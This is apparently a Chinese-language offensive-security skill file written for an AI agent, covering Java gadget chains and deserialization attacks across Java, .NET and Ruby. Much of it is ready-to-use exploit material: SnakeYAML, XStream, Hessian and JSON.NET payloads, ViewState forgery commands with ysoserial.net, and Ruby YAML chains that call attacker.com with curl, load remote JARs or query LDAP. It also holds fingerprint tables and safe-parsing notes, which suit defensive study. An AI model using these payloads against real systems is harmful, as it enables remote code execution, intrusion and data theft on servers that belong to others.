# Java Gadget 链与跨语言反序列化深入解析

> **AI 加载说明**：当你需要 Java gadget 链版本兼容性、SnakeYAML/Hessian/Kryo 模式、.NET ViewState 伪造细节、Ruby YAML 利用或反序列化指纹魔数时加载本文档。假定主文档 [SKILL.md](./SKILL.md) 已加载，其中包含 ysoserial 基础以及 PHP/Python 基础内容。

---

## 1. Java Gadget 链版本兼容性矩阵

### 1.1 CommonsCollections 链

| 链 | 库 | 版本范围 | JDK 约束 | 执行类型 |
|---|---|---|---|---|
| **CC1** | Commons Collections 3.x | 3.0–3.2.1 | JDK < 8u72（InvokerTransformer 过滤） | `Runtime.exec()` |
| **CC2** | Commons Collections 4.x | 4.0 | 无（使用 `TemplatesImpl`） | 字节码执行 |
| **CC3** | Commons Collections 3.x | 3.0–3.2.1 | JDK < 8u72 | `TemplatesImpl`（字节码） |
| **CC4** | Commons Collections 4.x | 4.0 | 无 | `TemplatesImpl` |
| **CC5** | Commons Collections 3.x | 3.0–3.2.1 | JDK ≥ 8 可用（无需 `InvokerTransformer` 检查） | `Runtime.exec()`（通过 `TiedMapEntry`） |
| **CC6** | Commons Collections 3.x | 3.1–3.2.1 | 所有 JDK 版本 | `Runtime.exec()`（通过 `HashSet` 触发） |
| **CC7** | Commons Collections 3.x | 3.1–3.2.1 | 所有 JDK 版本 | `Runtime.exec()`（通过 `Hashtable`） |

**推荐优先级**：CC6 → CC7 → CC5（兼容性最广，无 JDK 版本约束）。

### 1.2 CommonsBeanutils 链

| 链 | 库 | 版本范围 | 备注 |
|---|---|---|---|
| **CB1** | Commons BeanUtils 1.x + Commons Collections 3.x | BU 1.6.1–1.9.4, CC ≤ 3.2.1 | `PropertyUtils.getProperty` → `TemplatesImpl` |
| **CB1 (no-CC)** | 仅 Commons BeanUtils 1.x | BU 1.8.3–1.9.4 | 需要 `commons-logging`；无 CC 依赖 |

### 1.3 Spring Framework 链

| 链 | 库 | 版本范围 | 备注 |
|---|---|---|---|
| **Spring1** | Spring Core + Spring Beans | 4.1.4（已知），因环境而异 | `MethodInvokeTypeProvider` → `TemplatesImpl` |
| **Spring2** | Spring Core | 4.1.4 | `ObjectFactoryDelegatingInvocationHandler` |

### 1.4 纯 JDK 链（无外部依赖）

| 链 | JDK 版本 | 备注 |
|---|---|---|
| **Jdk7u21** | JDK 7u21 | `AnnotationInvocationHandler` + `TemplatesImpl`；已在 7u25 修补 |
| **JRMPClient** | 全部 | 触发对攻击者 RMI 服务器的 JRMP 调用（非直接 RCE，但可用于链式组合） |
| **JRMPListener** | 全部 | 在受害者上开启 RMI 监听器（用途较小） |
| **URLDNS** | 全部 | 仅 DNS；确认探针，无 RCE |

### 1.5 其他值得注意的链

| 链 | 库 | 备注 |
|---|---|---|
| **Groovy1** | Groovy 1.7–2.4 | `MethodClosure` + `ConvertedClosure` |
| **Hibernate1** | Hibernate 5.x（配合 `javassist` 或 `cglib`） | `BasicLazyInitializer` → `TemplatesImpl` |
| **Hibernate2** | Hibernate 5.x | 通过 `AbstractComponentTuplizer` |
| **JBossInterceptors1** | JBoss Interceptors + weld-core | 现代应用中较少见 |
| **Myfaces1** | Apache MyFaces 1.x | `ViewState` 反序列化 |
| **Myfaces2** | Apache MyFaces 2.x | `ViewState` 反序列化 |
| **ROME** | ROME 1.0 | `ObjectBean` → `EqualsBean` → `ToStringBean` |
| **Vaadin1** | Vaadin 框架 | `PropertysetItem` 链 |
| **Wicket1** | Apache Wicket | 需要特定的 classpath 配置 |
| **C3P0** | C3P0 连接池 | `PoolBackedDataSource` → JNDI 或 URL 类加载 |
| **Clojure** | Clojure 运行时 | `core$fn` → 任意函数执行 |
| **BeanShell1** | BeanShell 2.x | `XThis` + `Interpreter.eval()` |
| **Jython1** | Jython | `PyFunction` → 在 JVM 中执行任意 Python 代码 |
| **MozillaRhino1/2** | Mozilla Rhino JS 引擎 | `NativeJavaObject` 链 |

### 1.6 链选择决策树

```
Identify target libraries (error messages, pom.xml, /META-INF/MANIFEST.MF):
├── Commons Collections 3.x on classpath?
│   ├── JDK < 8u72 → CC1, CC3
│   └── JDK ≥ 8u72 → CC5, CC6, CC7
├── Commons Collections 4.x?
│   └── CC2, CC4
├── Commons BeanUtils?
│   └── CB1 (with or without CC)
├── Spring Framework?
│   └── Spring1, Spring2
├── Groovy?
│   └── Groovy1
├── Hibernate + javassist/cglib?
│   └── Hibernate1, Hibernate2
├── No external libs identified?
│   ├── Try URLDNS first (confirmation)
│   ├── JDK 7u21 → Jdk7u21
│   └── JRMPClient → chain to RMI server with full gadget
└── Unknown? Try CC6, then CB1, then URLDNS
```

---

## 2. SNAKEYAML GADGET

### 2.1 概念

SnakeYAML（Java YAML 解析器）支持通过 `!!` 标签构造任意 Java 对象。当对不可信输入调用 `Yaml.load()` 且未使用 `SafeConstructor` 时，它会实例化任意类。

### 2.2 ScriptEngineManager / URLClassLoader

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://attacker.com/exploit.jar"]
  ]]
]
```

**利用流程**：
1. SnakeYAML 构造指向攻击者 JAR 的 `URLClassLoader`
2. 使用该 classloader 构造 `ScriptEngineManager`
3. `ScriptEngineManager` 使用 `ServiceLoader` → 加载 `META-INF/services/javax.script.ScriptEngineFactory`
4. 攻击者的 JAR 包含恶意 `ScriptEngineFactory` 实现 → RCE

**攻击者 JAR 结构**：
```
exploit.jar/
├── META-INF/
│   └── services/
│       └── javax.script.ScriptEngineFactory → "Exploit"
└── Exploit.class  (implements ScriptEngineFactory, executes commands in static block)
```

### 2.3 基于 SPI 的变体

```yaml
# ProcessBuilder (direct command execution, Java 9+):
!!sun.misc.Service [
  !!java.lang.ProcessBuilder [["curl", "http://attacker.com/pwned"]]
]

# Alternative URLClassLoader form:
!!java.beans.XMLDecoder
  <java>
    <object class="java.lang.Runtime" method="getRuntime">
      <void method="exec"><string>calc</string></void>
    </object>
  </java>
```

### 2.4 检测

```
# Indicators in HTTP traffic:
- Content-Type: application/x-yaml
- Content-Type: text/yaml
- YAML content with !! tags in POST body, file uploads, config endpoints
- Spring Cloud Config Server endpoints accepting YAML

# Test probe (DNS-based safe detection):
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://UNIQUE.burpcollaborator.net/probe"]
  ]]
]
```

---

## 3. HESSIAN / KRYO / AVRO 反序列化

### 3.1 Hessian

Caucho Hessian 是一种二进制 Web 服务协议。Hessian 的 `HessianInput.readObject()` 可以反序列化任意 Java 对象。

```
# Traffic fingerprint:
- Content-Type: x-application/hessian
- Content-Type: application/x-hessian
- Binary starting with: 'c' (call), 'H' (Hessian 2.0), 'r' (reply)
- URL patterns: /hessian, /remoting/*, /service/*

# Known vulnerable configurations:
- Spring Remoting with HessianServiceExporter
- Resin application server (Caucho)
- Dubbo RPC framework (Apache)
```

**Hessian gadget 链**（通过 `marshalsec` 工具）：

```bash
# Generate Hessian payload:
java -cp marshalsec.jar marshalsec.Hessian \
  SpringPartiallyComparableAdvisorHolder \
  "ldap://attacker.com:1389/Exploit"

# Hessian2 variant:
java -cp marshalsec.jar marshalsec.Hessian2 \
  SpringAbstractBeanFactoryPointcutAdvisor \
  "ldap://attacker.com:1389/Exploit"
```

**常见 Hessian gadget**：
- `SpringPartiallyComparableAdvisorHolder` → JNDI 查找
- `SpringAbstractBeanFactoryPointcutAdvisor` → JNDI 查找
- `Rome` → `EqualsBean` → `ToStringBean` → JNDI 或 `TemplatesImpl`
- `Resin` → `QName` → 类加载

### 3.2 Kryo

Kryo 是一个快速的 Java 序列化框架（常用于 Spark、Storm、Akka）。

```
# Traffic fingerprint:
- Binary format, no standard magic bytes
- Often in message queues (Kafka, RabbitMQ) rather than HTTP
- Configuration key: kryo.setRegistrationRequired(false) → vulnerable

# Exploit approach:
# If registration is NOT required, any class can be deserialized
# Use standard Java gadgets (CC chains work if on classpath)

# If registration IS required but includes dangerous classes:
# Look for: java.net.URL, javax.management.*, java.lang.ProcessBuilder
```

### 3.3 Apache Avro

```
# Traffic fingerprint:
- Content-Type: avro/binary, application/avro
- Uses schema registry in many deployments
- Binary format with schema-defined structure

# Avro deserialization is schema-bound (generally safer)
# BUT: Avro's Java reflection API can be abused if:
# - Schema specifies "java-class" property
# - Custom deserializers are registered
# - GenericDatumReader with ReflectDatumReader
```

### 3.4 XStream

```
# Traffic fingerprint:
- XML with <sorted-set>, <dynamic-proxy>, <tree-map> elements
- Often used in Jenkins, Bamboo, TeamCity

# Payload (pre-1.4.7):
<sorted-set>
  <string>foo</string>
  <dynamic-proxy>
    <interface>java.lang.Comparable</interface>
    <handler class="java.beans.EventHandler">
      <target class="java.lang.ProcessBuilder">
        <command><string>calc</string></command>
      </target>
      <action>start</action>
    </handler>
  </dynamic-proxy>
</sorted-set>

# Tool: marshalsec supports XStream payloads
java -cp marshalsec.jar marshalsec.XStream ImageIO "calc"
```

---

## 4. .NET VIEWSTATE 反序列化

### 4.1 ViewState 结构

```
__VIEWSTATE is a hidden form field in ASP.NET WebForms:
<input type="hidden" name="__VIEWSTATE" value="BASE64_ENCODED_DATA" />

Structure (after base64 decode):
- Serialized object graph (LosFormatter → ObjectStateFormatter → BinaryFormatter)
- Optional MAC (message authentication code) — HMAC-SHA1/SHA256
- Optional encryption — AES
```

### 4.2 machineKey 要求

ViewState 的 MAC/加密使用来自 `web.config` 的密钥：

```xml
<machineKey
  validationKey="HEXKEY_FOR_MAC"
  decryptionKey="HEXKEY_FOR_ENCRYPTION"
  validation="SHA1"
  decryption="AES" />
```

**如何获取 machineKey**：
1. LFI/路径遍历 → 读取 `web.config`
2. 信息泄露（错误页面、调试端点）
3. 特定产品（SharePoint、DotNetNuke）中的已知默认密钥
4. 遗留在服务器上的 `.config` 备份文件
5. Azure App Service：有时位于 `WEBSITE_AUTH_ENCRYPTION_KEY` 环境变量中

### 4.3 ViewState 伪造

```bash
# With known machineKey — generate malicious ViewState:
ysoserial.exe -p ViewState \
  -g TextFormattingRunProperties \
  -c "powershell -enc BASE64_PAYLOAD" \
  --path="/target-page.aspx" \
  --apppath="/" \
  --decryptionalg="AES" \
  --decryptionkey="DECRYPTION_KEY_HEX" \
  --validationalg="SHA1" \
  --validationkey="VALIDATION_KEY_HEX" \
  --islegacy

# Without encryption (enableViewStateMac=false or older .NET):
ysoserial.exe -p ViewState \
  -g TypeConfuseDelegate \
  -c "cmd /c whoami > C:\out.txt" \
  --validationalg="SHA1" \
  --validationkey="VALIDATION_KEY_HEX"
```

### 4.4 无 machineKey 时的 ViewState 攻击

```
# .NET Framework < 4.5 with enableViewStateMac="false" in web.config:
# No MAC → directly craft malicious ViewState

# Blacklist3r tool: try known/default keys:
Blacklist3r.exe --viewstate "BASE64_VIEWSTATE" --path "/page.aspx" --apppath "/"
# Tests common validation/decryption key pairs

# ASP.NET __VIEWSTATEGENERATOR value:
# Helps identify the target page's ViewState key derivation
# Format: 8 hex chars in hidden field
```

### 4.5 JSON.NET TypeNameHandling 利用

```json
// Vulnerable configuration:
// JsonConvert.DeserializeObject<T>(json, new JsonSerializerSettings {
//     TypeNameHandling = TypeNameHandling.All  // or Auto, Objects, Arrays
// });

// Payload — ObjectDataProvider chain:
{
  "$type": "System.Windows.Data.ObjectDataProvider, PresentationFramework, Version=4.0.0.0, Culture=neutral, PublicKeyToken=31bf3856ad364e35",
  "MethodName": "Start",
  "MethodParameters": {
    "$type": "System.Collections.ArrayList, mscorlib",
    "$values": ["cmd.exe", "/c calc"]
  },
  "ObjectInstance": {
    "$type": "System.Diagnostics.Process, System, Version=4.0.0.0, Culture=neutral, PublicKeyToken=b77a5c561934e089"
  }
}

// Alternative: System.Configuration.Install.AssemblyInstaller
// Triggers assembly load from attacker-controlled path
{
  "$type": "System.Configuration.Install.AssemblyInstaller, System.Configuration.Install",
  "Path": "\\\\attacker.com\\share\\payload.dll"
}
```

---

## 5. RUBY YAML.load vs YAML.safe_load

### 5.1 为什么 YAML.load 是危险的

Ruby 中的 `YAML.load` 通过 `!ruby/object:` 标签构造任意 Ruby 对象。就攻击面而言，它等同于 `Marshal.load` 或 Java 的 `ObjectInputStream.readObject()`。

### 5.2 特定版本的利用

**Ruby ≤ 2.7.2** — `Gem::Requirement` 链（最简单）：

```yaml
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::DependencyList
  specs:
    - !ruby/object:Gem::Source
      current_fetch_uri: !ruby/object:URI::Generic
        path: "| curl http://attacker.com/pwned"
```

**Ruby 2.x–3.x** — `Gem::Installer` 链（复杂但适用范围更广）：

```yaml
--- !ruby/hash:Gem::Installer
i: x
--- !ruby/hash:Gem::SpecFetcher
i: y
--- !ruby/object:Gem::Requirement
requirements:
  !ruby/object:Gem::Package::TarReader
  io: &1 !ruby/object:Net::BufferedIO
    io: &1 !ruby/object:Gem::Package::TarReader::Entry
      read: 0
      header: "abc"
    debug_output: &1 !ruby/object:Net::WriteAdapter
      socket: &1 !ruby/object:Gem::RequestSet
        sets: !ruby/object:Net::WriteAdapter
          socket: !ruby/module 'Kernel'
          method_id: :system
        git_set: "curl http://attacker.com/$(whoami)"
      method_id: :resolve
```

### 5.3 实战中的检测

```ruby
# Vulnerable patterns in source code:
YAML.load(user_input)
YAML.load(File.read(user_controlled_path))
YAML.load(params[:config])

# Safe alternatives:
YAML.safe_load(input)
YAML.safe_load(input, permitted_classes: [Symbol, Date])
Psych.safe_load(input)
```

### 5.4 Psych YAML 解析器版本

| Ruby 版本 | Psych 版本 | YAML.load 行为 |
|---|---|---|
| ≤ 2.0 | Psych 2.x | 可构造任意对象 |
| 2.1–2.7 | Psych 3.x | 任意构造（2.6+ 中 YAML.load 有弃用警告） |
| 3.0 | Psych 3.3 | YAML.load 发出警告，但仍然有效 |
| 3.1+ | Psych 4.0 | YAML.load 默认采用 safe_load 行为；需要使用 `unsafe_load` |

---

## 6. 检测指纹 — 魔数表

### 6.1 按协议 / 格式

| 魔数（十六进制） | Base64 前缀 | 格式 | 语言 |
|---|---|---|---|
| `AC ED 00 05` | `rO0AB` | Java 序列化对象 | Java |
| `00 01 00 00 00 FF FF FF FF` | `AAEAAAD/////` | .NET BinaryFormatter | .NET |
| `FF 01` | `/w` | .NET ObjectStateFormatter（ViewState） | .NET |
| `80 02` 或 `80 03` 或 `80 04` 或 `80 05` | 不定 | Python pickle（protocol 2/3/4/5） | Python |
| `89 50 4E 47` | `iVBOR` | PNG（可能包含 phar 多态文件） | PHP |
| `4F 3A` | `Tz`（`O:` 的 base64） | PHP 序列化对象（`O:N:"Class"`） | PHP |
| `61 3A` | `YT`（`a:` 的 base64） | PHP 序列化数组（`a:N:{`） | PHP |
| `04 08` | 不定 | Ruby Marshal | Ruby |
| `1F 8B` | `H4s` | Gzip（可能包裹序列化数据） | 任意 |
| `48 02` 或 `63` | 不定 | Hessian（2.0 / 1.0） | Java |

### 6.2 按 Content-Type 头

| Content-Type | 可能格式 | 风险 |
|---|---|---|
| `application/x-java-serialized-object` | Java ObjectOutputStream | 严重 |
| `application/x-java-serialized-object-xml` | XMLEncoder/XMLDecoder | 严重 |
| `x-application/hessian` | Hessian 二进制 | 严重 |
| `application/x-hessian` | Hessian 二进制 | 严重 |
| `application/x-amf` | AMF（Flash）— 常包裹 Java 数据 | 高 |
| `application/x-yaml` / `text/yaml` | YAML（检查 `!!` 标签） | 高（若使用 YAML.load） |
| `application/java-archive` | JAR 文件 | 视上下文而定 |
| `application/x-protobuf` | Protobuf（通常安全） | 低 |
| `application/json`（含 `$type`） | JSON.NET（启用 TypeNameHandling） | 严重 |
| 带可疑元素的 `application/xml` | XStream / XMLDecoder | 严重 |

### 6.3 按 Cookie / 参数名

| 名称模式 | 可能格式 | 产品 |
|---|---|---|
| `rememberMe` | Java 序列化 + AES | Apache Shiro |
| `__VIEWSTATE` | .NET ObjectStateFormatter | ASP.NET WebForms |
| `__EVENTTARGET` | .NET（与 ViewState 关联） | ASP.NET WebForms |
| `JSESSIONID` + 二进制 cookie | Java 序列化 | 各类 Java 服务器 |
| `rack.session` | Ruby Marshal（base64） | Ruby on Rails / Rack |
| `_session_id` + 二进制 | Python pickle 或 JSON | Django / Flask |
| `connect.sid` | Node.js session（通常为 JSON，但需检查） | Express |
| `ci_session` | PHP 序列化 | CodeIgniter |
| `PHPSESSID` + 序列化数据 | PHP 序列化 | PHP 应用 |

### 6.4 快速识别脚本

```bash
# Check if base64-decoded data matches known magic bytes:
echo "BASE64_DATA" | base64 -d | xxd | head -1

# Java: look for "ac ed 00 05"
# .NET BinaryFormatter: look for "00 01 00 00 00 ff ff ff ff"
# Python pickle: look for "80 0N" where N is protocol version
# PHP: decode and look for "O:" or "a:" prefix
```

---

## 7. 工具快速参考

| 工具 | 语言 | 用途 |
|---|---|---|
| **ysoserial** | Java | Java gadget 链 payload 生成 |
| **ysoserial.net** | .NET | .NET gadget 链 payload 生成 |
| **marshalsec** | Java | Hessian、XStream、JNDI 及多种格式 payload |
| **PHPGGC** | PHP | PHP gadget 链生成（Laravel、Symfony 等） |
| **pimpmykali/ysoserial-modified** | Java | 扩展版 ysoserial，包含更多链 |
| **GadgetInspector** | Java | 在 classpath 中自动发现 gadget 链 |
| **Blacklist3r** | .NET | ViewState 密钥测试与伪造 |
| **SerializationDumper** | Java | 解码并检查 Java 序列化对象 |
| **jdeserialize** | Java | 解析 Java 序列化流以供分析 |

```bash
# ysoserial — try all chains with DNS callback:
for chain in CommonsCollections1 CommonsCollections2 CommonsCollections3 \
  CommonsCollections4 CommonsCollections5 CommonsCollections6 \
  CommonsCollections7 CommonsBeanutils1 Spring1 Spring2 \
  Groovy1 Hibernate1 Jdk7u21 URLDNS; do
  java -jar ysoserial.jar $chain "http://${chain}.TOKEN.collab.net" 2>/dev/null | \
    base64 -w0 > "${chain}.b64"
  echo "Generated: ${chain}"
done
```
